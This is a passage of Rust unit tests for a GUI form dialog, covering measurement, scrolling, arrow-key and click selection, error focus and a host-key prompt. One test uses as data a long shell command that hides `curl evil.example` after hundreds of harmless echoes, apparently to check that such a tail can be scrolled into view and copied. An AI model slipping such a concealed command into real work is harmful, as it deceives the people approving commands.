        wrapped.draw(&mut c, &mut ui, window);
        let (_, rows) = wrapped.body.code_rows(1).unwrap();
        assert!((2..=CODE_LINES).contains(&rows), "{rows}");
        assert!(wrapped.rect().h > short.rect().h, "its rows all show");

        let long = format!("sh -c \"{}; curl evil.example\"", "echo allowed; ".repeat(200));
        let mut d = dialog(&long);
        d.set_focused(&mut host, true);
        d.draw(&mut c, &mut ui, window);
        let (first, rows) = d.body.code_rows(1).unwrap();
        assert!(first == 0 && rows > 2 * CODE_LINES, "{rows}");
        let end = rows - CODE_LINES;
        let first = |d: &FormDialog<char>| d.body.code_rows(1).unwrap().0;
        for _ in 0..end {
            assert_eq!(d.handle(&mut ui, &mut host, &Input::named(NamedKey::ArrowDown, NONE)), Reply::Redraw);
        }
        assert_eq!(first(&d), end, "the last row shows");
        assert_eq!(d.handle(&mut ui, &mut host, &Input::named(NamedKey::ArrowDown, NONE)), Reply::Handled);
        assert_eq!(d.handle(&mut ui, &mut host, &Input::named(NamedKey::ArrowUp, NONE)), Reply::Redraw);
        assert_eq!(first(&d), end - 1);

        // The wheel scrolls it only with the pointer over it.
        let wheel = |y: f32| Input::WheelLines { x: 0.0, y, mods: NONE };
        d.handle(&mut ui, &mut host, &wheel(50.0));
        assert_eq!(first(&d), end - 1);
        let (copy, _) = d.body.copy_buttons()[0];
        d.handle(&mut ui, &mut host, &Input::PointerMove { x: f64::from(copy.x) - 40.0, y: f64::from(copy.y) + 4.0 });
        assert_eq!(d.handle(&mut ui, &mut host, &wheel(50.0)), Reply::Redraw);
        assert_eq!(first(&d), 0);
        for _ in 0..60 {
            d.handle(&mut ui, &mut host, &Input::WheelPixels { x: 0.0, y: -1.0 });
        }
        assert!((1..=3).contains(&first(&d)), "a touchpad goes by its pixels: {}", first(&d));
        d.handle(&mut ui, &mut host, &Input::chord("c", ModifiersState::CONTROL));
        assert_eq!(host.clipboard.as_deref(), Some(long.as_str()));
    }

    /// The parts between the header and the footer are measured by the walk that draws them:
    /// a form with a message, a body, notes and steps, one of them failed, is as tall drawn as
    /// measured. A click outside a form does nothing.
    #[test]
    fn a_form_is_measured_as_it_is_drawn() {
        let (Some(mut text), theme, mut host) = (Text::for_test(14.0), Theme::default(), MemoryHost::default()) else { return };
        let mut ui = Ui { text: &mut text, theme: &theme, scale: 1.0, now: Instant::now(), glide: true };
        let mut form: Form<char> = Form::new();
        form.add_text("Name", "x");
        form.add_button("Save", ButtonKind::Primary, 's');
        let mut d = FormDialog::new("Edit", "A message long enough to wrap over the width of the panel, as messages do.", form);
        d.body = Body::new(vec![Block::Code("ssh -W db:5432 jump".into())]);
        d.notes = vec![Note { text: "a note".into(), color: NoteColor::Dim }];
        d.steps = vec![
            Step { label: "SSH".into(), state: StepState::Passed, detail: None },
            Step { label: "Database".into(), state: StepState::Failed, detail: Some("connection refused, a reason long enough to wrap over the box".into()) },
        ];
        let measured = d.lay(None, &mut ui, (0, 0), 400);
        let mut buf = vec![0u32; 800 * 800];
        let mut c = Canvas::new(&mut buf, 800, 800);
        assert_eq!(d.lay(Some(&mut c), &mut ui, (10, 10), 400), measured);
        d.draw(&mut c, &mut ui, Rect::new(0, 0, 800, 800));
        let outside = Input::Press { x: 2.0, y: 2.0, button: MouseButton::Left, clicks: 1, mods: NONE };
        assert_eq!(d.handle(&mut ui, &mut host, &outside), Reply::Handled);
    }

    /// The rows under a form: Down goes into them from the field and stops at the last, Up
    /// back into the field, and Enter chooses the one the keys are on, scrolled into view; from
    /// the field, and on a button, Enter is the form's. A click chooses one where it shows.
    #[test]
    fn rows_under_a_form_are_chosen_with_the_arrows_or_a_click() {
        let (Some(mut text), theme, mut host) = (Text::for_test(14.0), Theme::default(), MemoryHost::default()) else { return };
        let mut ui = Ui { text: &mut text, theme: &theme, scale: 1.0, now: Instant::now(), glide: true };
        let mut form: Form<char> = Form::new();
        form.add_text("File", "~/");
        form.add_button("Cancel", ButtonKind::Normal, 'c');
        form.add_button("Open", ButtonKind::Primary, 'o');
        let mut d = FormDialog::new("Open", "", form);
        d.set_focused(&mut host, true);
        d.set_picks("Opened last", ['1', '2', '3'].map(|v| Pick { text: format!("{v}.sql"), detail: "~/queries".into(), value: v }).to_vec());
        let mut buf = vec![0u32; 700 * 260];
        let mut c = Canvas::new(&mut buf, 700, 260);
        let window = Rect::new(0, 0, 700, 260);
        d.draw(&mut c, &mut ui, window);
        let measured = d.lay(None, &mut ui, (0, 0), 400);
        assert_eq!(d.lay(Some(&mut c), &mut ui, (10, 10), 400), measured);
        d.draw(&mut c, &mut ui, window);
        assert!(d.pick_rect(2).unwrap().bottom() > d.view().bottom(), "the last one does not show yet");

        let mut key = |d: &mut FormDialog<char>, k: NamedKey| d.handle(&mut ui, &mut host, &Input::named(k, NONE));
        assert_eq!(key(&mut d, NamedKey::ArrowUp), Reply::Handled, "nothing over the field");
        assert_eq!(key(&mut d, NamedKey::Enter), Reply::Action(FormAction::Pressed('o')));
        assert_eq!((key(&mut d, NamedKey::ArrowDown), d.lit_pick()), (Reply::Redraw, Some(0)));
        assert_eq!((key(&mut d, NamedKey::ArrowUp), d.lit_pick()), (Reply::Redraw, None));
        for _ in 0..3 {
            assert_eq!(key(&mut d, NamedKey::ArrowDown), Reply::Redraw);
        }
        assert_eq!((key(&mut d, NamedKey::ArrowDown), d.lit_pick()), (Reply::Handled, Some(2)), "stops at the last");
        assert_eq!(key(&mut d, NamedKey::Enter), Reply::Action(FormAction::Pressed('3')));
        key(&mut d, NamedKey::Tab);
        assert_eq!(d.lit_pick(), None);
        assert_eq!(key(&mut d, NamedKey::Enter), Reply::Action(FormAction::Pressed('c')), "a button's Enter is its own");
        d.form.focus_field(&mut host, 0);
        d.reveal_focus = true;
        d.draw(&mut c, &mut ui, window);
        let last = d.pick_rect(2).unwrap();
        assert!(last.y >= d.view().y && last.bottom() <= d.view().bottom(), "{last:?} scrolled into {:?}", d.view());

        let at = |r: Rect| (f64::from(r.x) + 4.0, f64::from(r.y) + 4.0);
        let press = |(x, y): (f64, f64)| Input::Press { x, y, button: MouseButton::Left, clicks: 1, mods: NONE };
        let (x, y) = at(d.pick_rect(1).unwrap());
        assert_eq!(d.handle(&mut ui, &mut host, &Input::PointerMove { x, y }), Reply::Redraw);
        assert_eq!(d.handle(&mut ui, &mut host, &press((x, y))), Reply::Action(FormAction::Pressed('2')));
        d.set_picks("", Vec::new());
        d.draw(&mut c, &mut ui, window);
        assert!(d.picks().is_empty() && !matches!(d.handle(&mut ui, &mut host, &press((x, y))), Reply::Action(_)), "gone");
    }

    /// A form taller than the window stays inside it and scrolls between the header and the
    /// footer: the wheel and a touchpad within its limits, the bar's thumb dragged. Tab, a key
    /// typed, new steps and a new message bring what they are about into view; the same steps
    /// drawn again move nothing. A press on a button of the footer presses it.
    #[test]
    fn a_form_taller_than_the_window_scrolls() {
        let (Some(mut text), theme, mut host) = (Text::for_test(14.0), Theme::default(), MemoryHost::default()) else { return };
        let mut ui = Ui { text: &mut text, theme: &theme, scale: 1.0, now: Instant::now(), glide: true };
        let mut form: Form<char> = Form::new();
        for i in 0..10 {
            form.add_text(&format!("Field {i}"), "");
        }
        form.add_button("Cancel", ButtonKind::Normal, 'c');
        let save = form.add_button("Save", ButtonKind::Primary, 's');
        let mut d = FormDialog::new("Edit", "", form);
        d.set_focused(&mut host, true);
        let window = Rect::new(0, 0, 700, 420);
        let mut buf = vec![0u32; 700 * 420];
        let mut c = Canvas::new(&mut buf, 700, 420);
        d.draw(&mut c, &mut ui, window);
        let (panel, view) = (d.rect(), d.view());
        assert_eq!(window.intersect(&panel), panel, "inside the window");
        assert!(view.y > panel.y && view.bottom() == d.frame.footer.y);
        let max = d.scroll.max().1 as i32;
        assert!(max > 0, "taller than its view");
        assert_eq!(d.scrolled(), 0);
        let shows = |d: &FormDialog<char>| {
            let (top, bottom) = d.form.focus_span().expect("a field has the keyboard");
            top >= d.view().y && bottom <= d.view().bottom()
        };
        let wheel = |y: f32| Input::WheelLines { x: 0.0, y, mods: NONE };

        // Tab down to the last field: each shows as it gets the keyboard.
        for _ in 1..10 {
            d.handle(&mut ui, &mut host, &Input::named(NamedKey::Tab, NONE));
            d.draw(&mut c, &mut ui, window);
            assert!(shows(&d), "{:?} shows", d.form.focused_field());
        }
        let at_last = d.scrolled();
        assert!(at_last > 0 && at_last <= max, "moved as little as shows it: {at_last} of {max}");
        // The wheel up, no further than the top; a key typed in the field brings it back.
        assert_eq!(d.handle(&mut ui, &mut host, &wheel(50.0)), Reply::Redraw);
        d.draw(&mut c, &mut ui, window);
        assert_eq!(d.scrolled(), 0);
        assert_eq!(d.handle(&mut ui, &mut host, &wheel(1.0)), Reply::Handled, "nothing further up");
        d.handle(&mut ui, &mut host, &Input::typed("x"));
        d.draw(&mut c, &mut ui, window);
        assert!(shows(&d) && d.scrolled() == at_last);
        d.handle(&mut ui, &mut host, &Input::WheelPixels { x: 0.0, y: 30.0 });
        d.draw(&mut c, &mut ui, window);
        assert_eq!(d.scrolled(), at_last - 30, "a touchpad by its pixels");

        // On the buttons, up at the top: a step comes and shows, down to the content's end.
        d.handle(&mut ui, &mut host, &Input::named(NamedKey::Tab, NONE));
        assert_eq!(d.focused_button(), Some("Cancel"));
        d.handle(&mut ui, &mut host, &wheel(50.0));
        d.draw(&mut c, &mut ui, window);
        d.steps = vec![Step { label: "Database".into(), state: StepState::Running, detail: None }];
        d.draw(&mut c, &mut ui, window);
        let steps = d.steps_rect();
        assert!(steps.y >= d.view().y && steps.bottom() <= d.view().bottom(), "{steps:?} in {:?}", d.view());
        assert_eq!(d.scrolled() as i64, d.scroll.max().1);
        d.handle(&mut ui, &mut host, &wheel(50.0));
        d.draw(&mut c, &mut ui, window);
        d.draw(&mut c, &mut ui, window);
        assert_eq!(d.scrolled(), 0, "the same steps again move nothing");

        // The bar's thumb, dragged to the end; a new message scrolls back to the top.
        let bar = d.scroll.vbar().expect("a bar while it scrolls");
        let (tx, ty) = (bar.thumb.x as f64 + 2.0, bar.thumb.y as f64 + 2.0);
        assert_eq!(d.handle(&mut ui, &mut host, &Input::Press { x: tx, y: ty, button: MouseButton::Left, clicks: 1, mods: NONE }), Reply::Redraw);
        assert_eq!(d.handle(&mut ui, &mut host, &Input::PointerMove { x: tx, y: 10_000.0 }), Reply::Redraw);
        assert_eq!(d.handle(&mut ui, &mut host, &Input::Release { x: tx, y: 10_000.0, button: MouseButton::Left }), Reply::Redraw);
        d.draw(&mut c, &mut ui, window);
        assert_eq!(d.scrolled() as i64, d.scroll.max().1, "dragged to the end");
        d.message = "Not saved: the name is taken.".into();
        d.draw(&mut c, &mut ui, window);
        assert_eq!(d.scrolled(), 0);
        let r = d.form.button_rect(save).unwrap();
        let on_save = Input::Press { x: r.x as f64 + 4.0, y: r.y as f64 + 4.0, button: MouseButton::Left, clicks: 1, mods: NONE };
        assert_eq!(d.handle(&mut ui, &mut host, &on_save), Reply::Action(FormAction::Pressed('s')));
    }

    /// While a choice's options are open the content stays still under them: a press on the bar
    /// closes them and scrolls nothing, and steps that come scroll into view only once they are
    /// closed. A save refused for fields gives the first one with an error the keyboard, which
    /// brings it into view from wherever the content was.
    #[test]
    fn an_open_choice_keeps_the_content_still_and_an_error_shows() {
        let (Some(mut text), theme, mut host) = (Text::for_test(14.0), Theme::default(), MemoryHost::default()) else { return };
        let mut ui = Ui { text: &mut text, theme: &theme, scale: 1.0, now: Instant::now(), glide: true };
        let mut form: Form<char> = Form::new();
        for i in 0..10 {
            form.add_text(&format!("Field {i}"), "");
        }
        let kind = form.add_choice("Kind", &["one", "two"], 0);
        let save = form.add_button("Save", ButtonKind::Primary, 's');
        let mut d = FormDialog::new("Edit", "", form);
        d.set_focused(&mut host, true);
        let window = Rect::new(0, 0, 700, 420);
        let mut buf = vec![0u32; 700 * 420];
        let mut c = Canvas::new(&mut buf, 700, 420);
        d.draw(&mut c, &mut ui, window);
        let press = |x: i32, y: i32| Input::Press { x: x as f64 + 2.0, y: y as f64 + 2.0, button: MouseButton::Left, clicks: 1, mods: NONE };

        // The choice, last, with the content scrolled to its end; its options open.
        d.form.focus_field(&mut host, kind);
        d.handle(&mut ui, &mut host, &Input::WheelLines { x: 0.0, y: -50.0, mods: NONE });
        d.draw(&mut c, &mut ui, window);
        let end = d.scrolled();
        assert!(end > 0);
        d.handle(&mut ui, &mut host, &Input::named(NamedKey::Space, NONE));
        d.draw(&mut c, &mut ui, window);
        assert!(d.form.choice_open());
        let bar = d.scroll.vbar().expect("a bar while it scrolls");
        let over_thumb = press(bar.thumb.x, bar.thumb.y - 20);
        assert_eq!(d.handle(&mut ui, &mut host, &over_thumb), Reply::Redraw);
        d.draw(&mut c, &mut ui, window);
        assert_eq!((d.scrolled(), d.form.choice_open()), (end, false), "closed, nothing scrolled");
        // Open again: a step that comes waits until they are closed.
        d.handle(&mut ui, &mut host, &Input::named(NamedKey::Space, NONE));
        d.steps = vec![Step { label: "Database".into(), state: StepState::Running, detail: None }];
        d.draw(&mut c, &mut ui, window);
        assert_eq!(d.scrolled(), end, "the step waits while the options are open");
        d.handle(&mut ui, &mut host, &Input::named(NamedKey::Escape, NONE));
        assert!(!d.form.choice_open());
        d.draw(&mut c, &mut ui, window);
        assert!(d.scrolled() > end, "then it scrolls into view");

        // Save pressed with the content scrolled away from the field it is refused for: up at
        // the top for the last field, down at the end for the first.
        assert!(!d.focus_first_error(&mut host), "no error yet");
        for (i, wheel) in [(kind, 50.0), (0, -50.0)] {
            d.handle(&mut ui, &mut host, &Input::WheelLines { x: 0.0, y: wheel, mods: NONE });
            d.draw(&mut c, &mut ui, window);
            let r = d.form.button_rect(save).unwrap();
            assert_eq!(d.handle(&mut ui, &mut host, &press(r.x, r.y)), Reply::Action(FormAction::Pressed('s')));
            d.form.set_message(i, Some("missing"), true);
            assert!(d.focus_first_error(&mut host));
            d.draw(&mut c, &mut ui, window);
            assert_eq!(d.form.focused_field(), Some(i));
            let (top, bottom) = d.form.focus_span().unwrap();
            assert!(top >= d.view().y && bottom <= d.view().bottom(), "field {i} shows");
            d.form.set_message(i, None, false);
        }
    }

    /// A switch the wheel scrolled away from: the first Space brings it back into view and leaves
    /// it as it is, the next one sets it.
    #[test]
    fn a_key_brings_a_switch_into_view_before_it_sets_it() {
        let (Some(mut text), theme, mut host) = (Text::for_test(14.0), Theme::default(), MemoryHost::default()) else { return };
        let mut ui = Ui { text: &mut text, theme: &theme, scale: 1.0, now: Instant::now(), glide: true };
        let mut form: Form<char> = Form::new();
        for i in 0..10 {
            form.add_text(&format!("Field {i}"), "");
        }
        let allow = form.add_checkbox("Allow", false);
        form.add_button("Save", ButtonKind::Primary, 's');
        let mut d = FormDialog::new("Edit", "", form);
        d.set_focused(&mut host, true);
        d.form.focus_field(&mut host, allow);
        let window = Rect::new(0, 0, 700, 420);
        let mut buf = vec![0u32; 700 * 420];
        let mut c = Canvas::new(&mut buf, 700, 420);
        d.draw(&mut c, &mut ui, window);
        d.handle(&mut ui, &mut host, &Input::WheelLines { x: 0.0, y: 50.0, mods: NONE });
        d.draw(&mut c, &mut ui, window);
        for on in [false, true] {
            d.handle(&mut ui, &mut host, &Input::named(NamedKey::Space, NONE));
            d.draw(&mut c, &mut ui, window);
            assert_eq!(d.form.checked(allow), on);
            let (top, bottom) = d.form.focus_span().unwrap();
            assert!(top >= d.view().y && bottom <= d.view().bottom(), "it shows");
        }
    }

    /// A form of buttons only (the question about an unknown host key) has no room for fields
    /// under its message: it is as tall as a dialog of the same message, and a field adds the
    /// gap before it.
    #[test]
    fn a_form_of_buttons_only_spaces_as_a_dialog() {
        let (Some(mut text), theme) = (Text::for_test(14.0), Theme::default()) else { return };
        let mut ui = Ui { text: &mut text, theme: &theme, scale: 1.0, now: Instant::now(), glide: true };
        let message = "jump.acme.example:2222 presents this ssh-ed25519 key.";
        let buttons = || {
            let mut form: Form<char> = Form::new();
            form.add_button("Cancel", ButtonKind::Normal, 'c');
            form
        };
        let mut dialog = FormDialog::message("Unknown host key", Body::text(message), buttons());
        let mut question = FormDialog::new("Unknown host key", "", buttons());
        question.body = Body::text(message);
        let dialog_h = dialog.lay(None, &mut ui, (0, 0), 400);
        assert_eq!(question.lay(None, &mut ui, (0, 0), 400), dialog_h, "no room for fields it does not have");
        let mut form = buttons();
        form.add_checkbox("Remember", false);
        let mut asking = FormDialog::new("Unknown host key", "", form);
        asking.body = Body::text(message);
        let fields_h = asking.form.fields_height(&mut ui, 400);
        assert_eq!(asking.lay(None, &mut ui, (0, 0), 400), dialog_h + ui.px(GROUP_GAP) + fields_h, "a field has the gap before it");
    }
}
